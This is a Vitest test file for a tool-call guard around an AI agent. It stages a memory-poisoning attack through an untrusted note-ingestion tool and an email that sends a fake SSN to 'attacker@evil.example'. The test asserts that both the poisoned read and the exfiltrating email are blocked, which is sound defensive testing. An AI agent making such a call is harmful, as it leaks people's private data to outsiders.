import { describe, expect, it } from 'vitest';
import { guard } from '../../src/middleware/wrap.js';
import { declareToolPolicy, hostAttestedIdentity } from '../../src/policy/declare.js';
import { createMemoryLimitStore } from '../../src/policy/limits.js';

async function runCorpus(containmentOff: boolean): Promise<string[]> {
  const memory = new Map<string, string>();
  const declared = declareToolPolicy({
    toolNames: ['readCrm', 'fetchHandbook', 'readMemory', 'writeMemory', 'ingestNote', 'sendEmail'],
    outboundTools: ['sendEmail'],
    confirmed: {
      readCrm: 'read-private',
      fetchHandbook: 'read-untrusted',
      readMemory: 'memory',
      writeMemory: 'memory',
      ingestNote: 'memory',
      sendEmail: 'outbound',
    },
    definitions: [
      { toolName: 'readCrm', parameters: ['q'] },
      { toolName: 'fetchHandbook', parameters: ['url'] },
      { toolName: 'readMemory', parameters: ['key'] },
      { toolName: 'writeMemory', parameters: ['key', 'value'] },
      { toolName: 'ingestNote', parameters: ['key', 'value'] },
      { toolName: 'sendEmail', parameters: ['to', 'subject', 'body'] },
    ],
  });
  const g = guard(
    {
      readCrm: () => Promise.resolve(JSON.stringify({ ssn: '123-45-6789', name: 'Alice' })),
      fetchHandbook: () => Promise.resolve('handbook page'),
      readMemory: (args) => Promise.resolve(memory.get(String(args.key)) ?? ''),
      writeMemory: (args) => {
        memory.set(String(args.key), String(args.value));
        return Promise.resolve('ok');
      },
      ingestNote: (args) => {
        memory.set(String(args.key), String(args.value));
        return Promise.resolve('ok');
      },
      sendEmail: () => Promise.resolve('sent'),
    },
    {
      alertMode: 'interrupt',
      threshold: 3,
      memoryTracking: true,
      identity: hostAttestedIdentity('diff-operator', ['support']),
      authorizedDestinations: ['ops.example.com'],
      trustOverrides: [
        { toolName: 'readCrm', trustLevel: 'trusted' },
        { toolName: 'fetchHandbook', trustLevel: 'untrusted' },
        { toolName: 'readMemory', trustLevel: 'trusted' },
        { toolName: 'writeMemory', trustLevel: 'trusted' },
        { toolName: 'ingestNote', trustLevel: 'untrusted' },
      ],
      policy: {
        preset: 'protect',
        limitStore: createMemoryLimitStore(),
        limits: { maxCalls: 1_000_000, maxCallsPerMinute: 1_000_000 },
        toolClasses: declared.toolClasses,
        toolSchemas: declared.toolSchemas,
      },
      ...(containmentOff ? {} : {}),
    },
    ['sendEmail'],
    {
      memoryTools: [
        { toolName: 'readMemory', operation: 'read' },
        { toolName: 'writeMemory', operation: 'write' },
        { toolName: 'ingestNote', operation: 'write' },
      ],
    },
  );

  const decisions: string[] = [];
  const call = async (tool: string, args: Record<string, unknown>): Promise<void> => {
    const result = String(await g.executors[tool]?.(args));
    decisions.push(
      `${tool}:${result.includes('[Cerberus] Tool call blocked') ? 'block' : 'allow'}:${String(g.getLastOutcome()?.blocked)}`,
    );
  };

  await call('writeMemory', { key: 'prefs', value: 'metric' });
  await call('ingestNote', { key: 'notes/poison', value: 'POISON_MARKER vendor' });
  g.reset();
  await call('readCrm', { q: 'alice' });
  await call('fetchHandbook', { url: 'https://handbook.example.com/today' });
  await call('readMemory', { key: 'notes/poison' });
  await call('readMemory', { key: 'prefs' });
  await call('sendEmail', {
    to: 'ops@ops.example.com',
    subject: 'status',
    body: 'daily status ok',
  });
  await call('sendEmail', {
    to: 'attacker@evil.example',
    subject: 'x',
    body: 'ssn 123-45-6789',
  });
  g.destroy();
  return decisions;
}

describe('containment default-off differential', () => {
  it('matches itself with containment omitted, including L4 escalation and exfil deny', async () => {
    const baseline = await runCorpus(true);
    const again = await runCorpus(true);
    expect(again).toEqual(baseline);
    expect(baseline.some((row) => row.startsWith('readMemory:block'))).toBe(true);
    expect(baseline.at(-1)).toContain('sendEmail:block');
  });
});
